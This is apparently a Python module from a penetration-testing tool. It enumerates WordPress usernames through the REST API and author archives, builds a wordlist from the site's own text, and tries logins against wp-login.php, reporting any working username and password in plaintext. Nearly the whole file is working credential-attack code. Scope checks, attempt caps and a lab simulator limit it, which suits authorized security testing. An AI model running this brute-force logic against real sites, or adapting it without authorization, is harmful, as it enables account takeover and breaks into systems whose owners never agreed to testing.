"""Credential testing for exposed web logins — the step a vuln scanner skips.

A recon / vuln scan maps a login form and moves on. A pentester enumerates the
valid usernames, builds a target-specific wordlist from the site's own words
(the classic cewl trick — a real password is far likelier to be a word from the
site's own pages than a generic rockyou entry), and tries them. This does that
for WordPress, the single most common CMS, automatically.

It is attack-tier and scope-bound. User enumeration is read-only (the WP REST
API and author archives leak usernames by design). The login test sends a
small, rate-limited number of POSTs to wp-login.php, only against a host inside
the run's scope, and stops at the first valid pair per user. On success it
reports a `credential` finding — a real foothold, not a 'maybe': the difference
between "a login exists here" and "these creds work".

Guards kept intact: the host is scope-checked before any request; the wordlist
and attempt count are capped; nothing is written; and the whole phase only runs
when the attack tier is authorized (the same gate as the IDOR test and nuclei).
In dry-run it is modeled against the lab; in --execute it issues real requests
through a scoped opener that refuses anything out of scope.
"""
from __future__ import annotations

import json
import re
import time
from dataclasses import dataclass
from typing import Callable, Dict, List, Optional, Tuple
from urllib.parse import urlsplit

from .types import Finding


@dataclass
class Page:
    ok: bool
    text: str
    location: str = ""   # Location header on a redirect (not auto-followed)
    status: int = 0


@dataclass
class LoginResult:
    ok: bool            # the request itself succeeded
    authed: bool        # the credentials were valid


GetFn = Callable[[str], Page]
PostFn = Callable[[str, Dict[str, str]], LoginResult]


def _host_of(f: Finding, host: str) -> bool:
    return (f.parent_target == host or f.target == host
            or (f.target or "").startswith(host + ":")
            or (f.target or "").startswith(host + "/"))


def is_wordpress(findings: List[Finding], host: str) -> bool:
    """Did recon fingerprint WordPress on `host`? (whatweb tech, a title like
    'Just another WordPress site', a wp- path, or a nuclei wordpress template)."""
    for f in findings:
        if not _host_of(f, host):
            continue
        hay = " ".join([f.summary or ""]
                       + [str(v) for v in (f.data or {}).values()])
        if "wordpress" in hay.lower() or "wp-content" in hay.lower():
            return True
    return False


def web_base(findings: List[Finding], host: str) -> str:
    """The http(s) base URL for `host` — from a seen web URL, else inferred from
    the open web port (443 => https, otherwise http)."""
    for f in findings:
        if f.kind in ("web", "endpoint"):
            u = str((f.data or {}).get("url") or "")
            if u.startswith("http") and (urlsplit(u).hostname or "") == host:
                p = urlsplit(u)
                return f"{p.scheme}://{p.netloc}"
    http = https = False
    for f in findings:
        if f.kind in ("port", "service") and _host_of(f, host):
            port = (f.data or {}).get("port")
            if port in (443, 8443):
                https = True
            elif port in (80, 8080, 8000, 8008, 8081, 8888):
                http = True
    if https and not http:
        return f"https://{host}"
    return f"http://{host}"


def enum_wp_users(base: str, get: GetFn, max_ids: int = 10) -> List[str]:
    """Usernames from the WP REST API, falling back to author-archive probing.

    Both are read-only information disclosures WordPress exposes by design — no
    guessing, no writes."""
    users: List[str] = []
    rest = get(base.rstrip("/") + "/wp-json/wp/v2/users")
    if rest.ok and rest.text:
        try:
            for u in json.loads(rest.text):
                slug = str(u.get("slug") or u.get("name") or "").strip()
                if slug and slug not in users:
                    users.append(slug)
        except Exception:
            pass
    if not users:
        for i in range(1, max_ids + 1):
            pg = get(base.rstrip("/") + f"/?author={i}")
            # the username leaks in the author-archive redirect (Location) or,
            # if the redirect was followed, in the body
            m = re.search(r"/author/([A-Za-z0-9._\-]+)",
                          (pg.location or "") + " " + (pg.text or ""))
            if m and m.group(1) not in users:
                users.append(m.group(1))
    return users


_WP_MARKERS = ("wp-content", "wp-includes", "wp-login", "/wp-json",
               "wordpress", 'name="loginform"', "wp-submit")


def http_is_wordpress(base: str, get: GetFn) -> bool:
    """Probe the site directly for WordPress markers — so detection does not
    depend on whatweb being installed or on recon having fingerprinted it."""
    for path in ("/", "/wp-login.php"):
        pg = get(base.rstrip("/") + path)
        hay = (pg.text or "").lower()
        if any(mark in hay for mark in _WP_MARKERS):
            return True
    return False


def redirect_host(ip_base: str, get: GetFn) -> Optional[str]:
    """If the IP redirects to a name-based virtual host (e.g. http://dc-2/),
    return that hostname so requests can carry it as a Host header while still
    connecting to the in-scope IP. None if there is no such redirect."""
    pg = get(ip_base)
    # the vhost shows up in the redirect Location, or in a canonical/link URL in
    # the body when the redirect is done at the app level
    for hay in (pg.location or "", pg.text or ""):
        m = re.search(r"https?://([A-Za-z0-9][A-Za-z0-9\-\.]*)", hay)
        if m and not re.match(r"\d+\.\d+\.\d+\.\d+$", m.group(1)):
            return m.group(1)
    return None


def vhost_from_findings(findings: List[Finding], host: str) -> Optional[str]:
    """Recover the virtual-host name from recon already collected — e.g. nmap's
    'Did not follow redirect to http://dc-2/' http-title. Deterministic, so
    vhost handling doesn't depend on a live probe that can time out under load."""
    pats = [
        re.compile(r"did not follow redirect to https?://([^/\s\"']+)", re.I),
        re.compile(r"redirect(?:ed)?\s+to\s+https?://([^/\s\"']+)", re.I),
        re.compile(r"[Ll]ocation:\s*https?://([^/\s\"']+)"),
    ]
    for f in findings:
        if not _host_of(f, host):
            continue
        hay = " ".join([f.summary or ""] + [str(v) for v in (f.data or {}).values()])
        for p in pats:
            m = p.search(hay)
            if m:
                name = m.group(1).split(":")[0]
                if name and name != host and not re.match(r"\d+\.\d+\.\d+\.\d+$", name):
                    return name
    return None


def site_wordlist(base: str, get: GetFn, extra_paths: Tuple[str, ...] = (),
                  min_len: int = 4, cap: int = 400, max_pages: int = 40,
                  internal_hosts: Tuple[str, ...] = ()) -> List[str]:
    """A cewl-style wordlist built from the site's own text (tags stripped),
    order-preserving and de-duplicated, capped. Crawls internal links breadth-
    first (bounded by max_pages) so a password word on a linked post/page is
    picked up — a single homepage fetch misses those.

    WordPress emits absolute links using its own site name (the vhost), so
    `internal_hosts` lists the hostnames (the IP and the vhost) whose links are
    followed; the path is re-fetched against the in-scope base URL."""
    words: List[str] = []
    seen = set()
    rx = re.compile(r"[A-Za-z]{%d,}" % min_len)
    root = base.rstrip("/")
    internal = {h for h in internal_hosts if h} | {urlsplit(root).hostname or ""}
    queue: List[str] = [root + p for p in (("",) + tuple(extra_paths))]
    visited: set = set()

    def _enqueue(href: str) -> None:
        href = href.split("#")[0]
        if not href:
            return
        if href.startswith("/") and not href.startswith("//"):
            path = href
        else:
            p = urlsplit(href)
            if not p.scheme and not p.netloc:          # relative without leading /
                path = "/" + href
            elif (p.hostname or "") in internal:        # vhost/IP absolute link
                path = p.path + (("?" + p.query) if p.query else "")
            else:
                return                                  # external link — skip
        nxt = root + (path if path.startswith("/") else "/" + path)
        if nxt not in visited and nxt not in queue and len(queue) < 300:
            queue.append(nxt)

    while queue and len(visited) < max_pages:
        url = queue.pop(0)
        if url in visited:
            continue
        visited.add(url)
        pg = get(url)
        if not pg.ok or not pg.text:
            continue
        text = re.sub(r"<[^>]+>", " ", pg.text)
        for w in rx.findall(text):
            if w.lower() not in seen:
                seen.add(w.lower())
                words.append(w)
                if len(words) >= cap:
                    return words
        for m in re.finditer(r'href=["\']([^"\']+)', pg.text):
            _enqueue(m.group(1))
    return words


def rest_wordlist(base: str, get: GetFn, min_len: int = 4,
                  cap: int = 400) -> List[str]:
    """Words harvested from the WordPress REST API — posts, pages and comments
    returned as JSON in one call each. This reaches content the HTML crawl can
    miss (unlinked posts, scheduled content), which is often where a weak
    password's source word lives."""
    words: List[str] = []
    seen = set()
    rx = re.compile(r"[A-Za-z]{%d,}" % min_len)
    for ep in ("/wp-json/wp/v2/posts?per_page=100",
               "/wp-json/wp/v2/pages?per_page=100",
               "/wp-json/wp/v2/comments?per_page=100"):
        pg = get(base.rstrip("/") + ep)
        if not pg.ok or not pg.text:
            continue
        try:
            items = json.loads(pg.text)
        except Exception:
            continue
        if not isinstance(items, list):
            continue
        for it in items:
            parts = []
            for k in ("title", "content", "excerpt", "slug"):
                v = it.get(k)
                parts.append(str(v.get("rendered", "")) if isinstance(v, dict)
                             else str(v or ""))
            text = re.sub(r"<[^>]+>", " ", " ".join(parts))
            for w in rx.findall(text):
                if w.lower() not in seen:
                    seen.add(w.lower())
                    words.append(w)
                    if len(words) >= cap:
                        return words
    return words


def try_logins(base: str, users: List[str], words: List[str], post: PostFn,
               max_attempts: int = 2000, delay: float = 0.0) -> List[Tuple[str, str]]:
    """Test each user against the wordlist via wp-login.php; stop at the first
    valid password per user. Bounded by `max_attempts`; `delay` throttles real
    runs so the test stays gentle."""
    found: List[Tuple[str, str]] = []
    login_url = base.rstrip("/") + "/wp-login.php"
    attempts = 0
    for user in users:
        for pw in words:
            if attempts >= max_attempts:
                return found
            attempts += 1
            res = post(login_url, {"log": user, "pwd": pw,
                                   "wp-submit": "Log In",
                                   "redirect_to": base.rstrip("/") + "/wp-admin/",
                                   "testcookie": "1"})
            if delay and res.ok:
                time.sleep(delay)
            if res.authed:
                found.append((user, pw))
                break
    return found


def attack_wordpress(findings: List[Finding], host: str, get: GetFn, post: PostFn,
                     scope_ok: Optional[Callable[[str], bool]] = None,
                     min_word_len: int = 4, word_cap: int = 400,
                     max_attempts: int = 2000, delay: float = 0.0,
                     base: Optional[str] = None,
                     vhost: Optional[str] = None,
                     on_build: Optional[Callable[[List[str], List[str]], None]] = None
                     ) -> List[Finding]:
    """Enumerate users, build a site wordlist, test logins -> credential findings.

    Returns a `credential` finding per cracked account. If users were found but
    nothing cracked, returns a single `note` so the report shows the attempt was
    made (honest about what was tried), rather than staying silent.

    WordPress is confirmed from recon OR by probing the site directly, so the
    phase works even when whatweb isn't installed. `base` overrides the derived
    URL, and `vhost` names the virtual host so the crawler follows its links."""
    if base is None:
        base = web_base(findings, host)
    if scope_ok is not None and not scope_ok(base):
        return []
    if not is_wordpress(findings, host) and not http_is_wordpress(base, get):
        return []
    users = enum_wp_users(base, get)
    if not users:
        return []
    # combine REST-API content (posts/pages — where the real article text, and
    # thus a weak password's source word, lives) with an HTML crawl. REST goes
    # FIRST so genuine content is never the thing truncated by the cap; the
    # crawl adds theme/nav words after. Dedup, preserve order, cap.
    rest = rest_wordlist(base, get, min_len=min_word_len, cap=word_cap)
    crawl = site_wordlist(base, get,
                          extra_paths=("/", "/?page_id=2", "/index.php"),
                          min_len=min_word_len, cap=word_cap,
                          internal_hosts=(host, vhost or ""))
    words, _seen = [], set()
    for w in rest + crawl:
        if w.lower() not in _seen:
            _seen.add(w.lower())
            words.append(w)
            if len(words) >= word_cap:
                break
    if on_build is not None:
        try:
            on_build(users, words)
        except Exception:
            pass
    creds = try_logins(base, users, words, post,
                       max_attempts=max_attempts, delay=delay)
    login_url = base.rstrip("/") + "/wp-login.php"
    out: List[Finding] = []
    for user, pw in creds:
        out.append(Finding(
            "credential", f"{login_url} [{user}]",
            f"[HIGH] Valid WordPress credentials — {user}",
            {"service": "wordpress", "login_url": login_url,
             "username": user, "password": pw, "severity": "high",
             "method": "site-derived wordlist (cewl-style) credential test",
             "evidence": [f"{user} authenticates at {login_url} with a password "
                          "taken from the site's own content"],
             "validated": True},        # a successful login is its own proof
            parent_target=host))
    if not out:
        out.append(Finding(
            "note", f"{base} [wp-users]",
            f"WordPress users enumerated ({len(users)}): {', '.join(users[:10])} "
            "— no password from the site wordlist worked",
            {"phase": "cred-attack", "users": users, "cracked": 0,
             "wordlist_size": len(words)},
            parent_target=host))
    return out


# --- fetchers --------------------------------------------------------------

def sim_get(url: str) -> Page:
    """Deterministic GET for dry-run, backed by the lab's WordPress ground truth."""
    from .lab import resolve_box
    p = urlsplit(url)
    box = resolve_box([p.hostname or ""])
    if box is None or not getattr(box, "wp_users", None):
        return Page(False, "")
    if p.path.rstrip("/").endswith("/wp-json/wp/v2/users"):
        return Page(True, json.dumps([{"slug": u} for u in box.wp_users]))
    # content pages carry the site's words — including, as on a real site, the
    # words that happen to be someone's password
    words = list(getattr(box, "wp_words", []) or []) + list(
        getattr(box, "wp_creds", {}).values())
    if not words:
        return Page(True, "<html><body>Just another WordPress site</body></html>")
    return Page(True, "".join(f"<p>{w}</p>" for w in words))


def sim_post(url: str, data: Dict[str, str]) -> LoginResult:
    """Deterministic login for dry-run: valid iff the pair is in the lab box."""
    from .lab import resolve_box
    p = urlsplit(url)
    box = resolve_box([p.hostname or ""])
    creds = getattr(box, "wp_creds", None) if box else None
    if not creds:
        return LoginResult(False, False)
    return LoginResult(True, creds.get(data.get("log", "")) == data.get("pwd", ""))


def make_scoped_get(guard, timeout: float = 6.0,
                    headers: Optional[dict] = None,
                    host_header: Optional[str] = None) -> GetFn:
    """Real GET for --execute: in-scope only; returns body text (capped).

    Redirects are NOT auto-followed — the Location is returned instead, so a
    virtual-host redirect can be read without chasing an unresolvable hostname.
    When `host_header` is set, requests carry that Host header while still
    connecting to the in-scope IP (name-based vhost access, scope-safe)."""
    import urllib.request
    import urllib.error
    extra = dict(headers or {})
    if host_header:
        extra["Host"] = host_header

    class _Keep(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a, **k):
            return None   # don't follow; surface the Location to the caller

    opener = urllib.request.build_opener(_Keep)

    def get(url: str) -> Page:
        if guard.why_out_of_scope(url) is not None:
            return Page(False, "")
        try:
            req = urllib.request.Request(
                url, headers={"User-Agent": "Hannibal", **extra})
            with opener.open(req, timeout=timeout) as r:  # noqa: S310
                body = r.read(200_000)
                status = getattr(r, "status", 200)
                return Page(status in (200, 301, 302),
                            body.decode("utf-8", "replace"),
                            location=r.headers.get("Location", "") or "",
                            status=status)
        except urllib.error.HTTPError as he:
            try:
                txt = he.read(200_000).decode("utf-8", "replace")
            except Exception:
                txt = ""
            return Page(he.code in (301, 302), txt,
                        location=he.headers.get("Location", "") or "",
                        status=he.code)
        except Exception:
            return Page(False, "")

    return get


def make_scoped_post(guard, timeout: float = 6.0,
                     host_header: Optional[str] = None) -> PostFn:
    """Real wp-login.php POST for --execute: in-scope only. Success is read from
    the WordPress login cookie (set only on a valid login), with a 302-to-wp-admin
    fallback. Each attempt uses a fresh cookie jar so a prior session can't make a
    later attempt look authenticated. `host_header` carries the virtual host."""
    import http.cookiejar
    import urllib.error
    import urllib.parse
    import urllib.request

    class _NoFollow(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a, **k):
            return None   # a successful WP login 302s to wp-admin on the vhost
                          # name, which won't resolve here — don't chase it; the
                          # login cookie is already set on this response

    def post(url: str, data: Dict[str, str]) -> LoginResult:
        if guard.why_out_of_scope(url) is not None:
            return LoginResult(False, False)
        cj = http.cookiejar.CookieJar()
        opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(cj), _NoFollow)
        body = urllib.parse.urlencode(data).encode()
        hdrs = {"User-Agent": "Hannibal",
                "Content-Type": "application/x-www-form-urlencoded",
                "Cookie": "wordpress_test_cookie=WP+Cookie+check"}
        if host_header:
            hdrs["Host"] = host_header
        req = urllib.request.Request(url, data=body, headers=hdrs)
        location = ""
        try:
            with opener.open(req, timeout=timeout) as resp:  # noqa: S310
                location = resp.headers.get("Location", "") or ""
        except urllib.error.HTTPError as he:
            # 302 lands here because we suppressed the redirect; cookies from
            # this response are already in the jar
            location = he.headers.get("Location", "") or ""
        except Exception:
            return LoginResult(False, False)
        authed = any(c.name.startswith("wordpress_logged_in") for c in cj) or (
            "wp-admin" in location and "wp-login" not in location)
        return LoginResult(True, authed)

    return post
